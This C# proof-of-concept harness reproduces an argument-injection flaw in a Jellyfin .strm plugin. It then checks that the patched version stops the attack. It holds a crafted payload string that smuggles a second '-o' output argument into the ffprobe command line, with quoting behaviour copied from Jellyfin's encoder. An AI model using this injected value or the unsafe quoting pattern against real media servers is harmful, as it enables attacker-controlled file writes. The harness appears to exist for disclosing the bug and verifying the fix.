// Faithful reproduction of the B1 ffprobe injection chain.
//
// MediaEncoder builds ONE argument string and hands it to ProcessStartInfo.Arguments
// (MediaBrowser.MediaEncoding/Encoder/MediaEncoder.cs:513-536). .NET then splits that string with
// its own Windows-style quota parser, so `-i "file:///etc/hostname" -o "/tmp/..."` really becomes
// four argv entries. Reproducing this in bash is not possible (bash strips the quotes), which is
// why this harness drives Process.Start directly.
//
// Two modes:
//   before  -> load the v1.0.0.0 plugin from /out, read its (unvalidated) ShortcutPath, and feed it
//              to ffprobe exactly the way Jellyfin would.
//   after   -> load the v1.1.0.0 plugin from /out2, let PathPolicy reject the line, and prove the
//              value that reaches ffprobe cannot carry a second argument.
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.CompilerServices;
using System.Runtime.Loader;
using MediaBrowser.Controller.Entities;
using Microsoft.Extensions.Logging;

internal static class Program
{
    // Exactly the review payload: the .strm line itself carries NO closing quote. EncodingUtils
    // wraps the whole value in one pair of quotes (`"\"" + path + "\""`), which is what turns
    // `-o "/tmp/injtest2/out.txt` into a well-formed, separate argv entry.
    private const string Payload = "file:///etc/hostname\" -o \"/tmp/injtest2/out.txt";
    private const string OutDir = "/tmp/injtest2";

    private static int Main(string[] args)
    {
        var pluginOut = args.Length > 0 ? args[0] : "/out";
        var label = args.Length > 1 ? args[1] : "plugin";

        AssemblyLoadContext.Default.Resolving += (ctx, name) =>
        {
            foreach (var dir in new[] { "/jfbin", pluginOut })
            {
                var candidate = Path.Combine(dir, name.Name + ".dll");
                if (File.Exists(candidate))
                {
                    return ctx.LoadFromAssemblyPath(candidate);
                }
            }

            return null;
        };

        var plugin = AssemblyLoadContext.Default.LoadFromAssemblyPath(Path.Combine(pluginOut, "StrmLocalPathFix.dll"));
        Console.WriteLine($"[{label}] plugin version {plugin.GetName().Version} loaded from {pluginOut}");

        var loggerFactory = LoggerFactory.Create(b => b.SetMinimumLevel(LogLevel.Trace));
        plugin.GetType("StrmLocalPathFix.Plugin", true)!
            .GetProperty("Log", BindingFlags.Public | BindingFlags.Static)!
            .SetValue(null, loggerFactory.CreateLogger("StrmLocalPathFix"));

        var prefix = plugin.GetType("StrmLocalPathFix.Patches.ProbeProviderPatch", true)!
            .GetMethod("Prefix", BindingFlags.Public | BindingFlags.Static)!;

        return Run(label, prefix);
    }

    // Deliberately a separate method: Main must JIT without resolving MediaBrowser.Controller
    // (see NewVideo below). Anything that names a Jellyfin type lives behind this frame.
    private static int Run(string label, MethodInfo prefix)
    {
        var work = Path.Combine(Path.GetTempPath(), "poc-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(work);
        var strm = Path.Combine(work, "movie.strm");
        File.WriteAllText(strm, Payload + "\n");

        var video = NewVideo(strm);
        prefix.Invoke(null, new object[] { video });

        var shortcut = video.ShortcutPath ?? string.Empty;
        Console.WriteLine($"[{label}] ShortcutPath after FetchShortcutInfo = '{shortcut}'");

        // The value the *patched* Prefix published. When PathPolicy rejects the line the prefix
        // returns false without writing ShortcutPath, so this stays at the database value (the
        // upstream "stale" URL) and Jellyfin keeps serving the previous remote source.
        var published = shortcut;

        if (Directory.Exists(OutDir))
        {
            Directory.Delete(OutDir, true);
        }

        Directory.CreateDirectory(OutDir);

        // Exactly MediaBrowser.MediaEncoding/Encoder/EncodingUtils.cs:61-71.
        var argument = published.Contains("://", StringComparison.Ordinal)
            ? "\"" + published + "\""
            : published.Replace("\\", "\\\\").Replace("\"", "\\\\\"");

        var argv = "-probesize 5000000 -analyzeduration 5000000 -i " + argument
            + " -threads 0 -v warning -print_format json -show_streams -show_format";
        Console.WriteLine($"[{label}] ffprobe args = {argv}");

        using var process = new Process
        {
            StartInfo = new ProcessStartInfo
            {
                FileName = "/usr/bin/ffprobe",
                Arguments = argv,
                UseShellExecute = false,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
            },
        };

        process.Start();
        var stdout = process.StandardOutput.ReadToEnd();
        var stderr = process.StandardError.ReadToEnd();
        process.WaitForExit();
        Console.WriteLine($"[{label}] ffprobe exit={process.ExitCode} stdout=[{stdout.Trim()}] stderr=[{stderr.Trim()}]");

        var injected = Path.Combine(OutDir, "out.txt");
        var created = File.Exists(injected);
        var size = created ? new FileInfo(injected).Length : 0;
        Console.WriteLine($"[{label}] RESULT: /tmp/injtest2/out.txt exists={created} size={size}");
        if (created)
        {
            Console.WriteLine($"[{label}] RESULT: content=[{File.ReadAllText(injected)}]");
        }

        Console.WriteLine($"[{label}] VULNERABLE={created}");
        Directory.Delete(work, true);
        return 0;
    }

    // Kept out of Main: Main must JIT without resolving MediaBrowser.Controller, which is only
    // reachable through the AssemblyLoadContext.Resolving hook registered at the top of Main.
    [MethodImpl(MethodImplOptions.NoInlining)]
    private static Video NewVideo(string strmPath)
    {
        var video = (Video)Activator.CreateInstance(typeof(Video))!;
        video.Path = strmPath;
        video.IsShortcut = true;
        video.ShortcutPath = "http://127.0.0.1:18096/stale";
        return video;
    }
}
